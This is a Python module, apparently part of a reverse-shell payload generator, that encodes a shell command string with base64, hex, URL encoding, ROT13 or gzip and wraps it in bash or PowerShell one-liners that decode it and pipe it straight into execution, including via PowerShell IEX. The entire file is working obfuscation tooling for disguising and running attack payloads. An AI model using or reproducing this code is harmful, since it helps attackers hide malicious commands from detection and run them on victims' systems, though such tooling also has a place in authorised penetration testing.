# main/utils/encoder.py
import base64
import urllib.parse
import codecs
import gzip
import io

ENCODING_METHODS = ["none", "base64", "hex", "url", "rot13", "gzip"]

def encode_shell(shell: str, method: str, lang: str = "bash") -> str:
    """
    Encodes the shell string using the specified method and wraps it
    in a decoder stub for the target language.
    """
    encoders = {
        "base64": encode_base64,
        "hex": encode_hex,
        "url": encode_url,
        "rot13": encode_rot13,
        "gzip": encode_gzip
    }
    encoder_func = encoders.get(method)
    if encoder_func:
        return encoder_func(shell, lang)
    return shell

def encode_base64(shell, lang):
    """Encodes shell in Base64 and provides a decoder."""
    encoded = base64.b64encode(shell.encode()).decode()
    if lang == "powershell":
        return f"[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{encoded}')) | IEX"
    return f"echo {encoded} | base64 -d | {lang}"

def encode_hex(shell, lang):
    """Encodes shell in Hex and provides a decoder."""
    encoded = shell.encode().hex()
    if lang == "powershell":
        return f"$h='{encoded}';$b=for($i=0;$i -lt $h.Length;$i+=2){{[Convert]::ToByte($h.Substring($i,2),16)}};[System.Text.Encoding]::UTF8.GetString($b) | IEX"
    return f"echo {encoded} | xxd -r -p | {lang}"

def encode_url(shell, lang):
    """Encodes shell using URL encoding and provides a decoder."""
    encoded = urllib.parse.quote(shell)
    return f'echo "{encoded}" | python3 -c "import urllib.parse,sys; print(urllib.parse.unquote(sys.stdin.read()))" | {lang}'

def encode_rot13(shell, lang):
    """Encodes shell using ROT13 and provides a decoder."""
    encoded = codecs.encode(shell, 'rot_13')
    return f'echo "{encoded}" | python3 -c "import codecs,sys; print(codecs.decode(sys.stdin.read(), \'rot_13\'))" | {lang}'

def encode_gzip(shell, lang):
    """Compresses shell using Gzip+Base64 and provides a decoder."""
    out = io.BytesIO()
    with gzip.GzipFile(fileobj=out, mode="wb") as f:
        f.write(shell.encode())
    encoded = base64.b64encode(out.getvalue()).decode()
    if lang == "powershell":
        return f"$d=[System.Convert]::FromBase64String('{encoded}');$ms=New-Object IO.MemoryStream(,$d);$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress);$sr=New-Object IO.StreamReader($gz);$cmd=$sr.ReadToEnd();IEX $cmd"
    return f'echo "{encoded}" | base64 -d | gunzip | {lang}'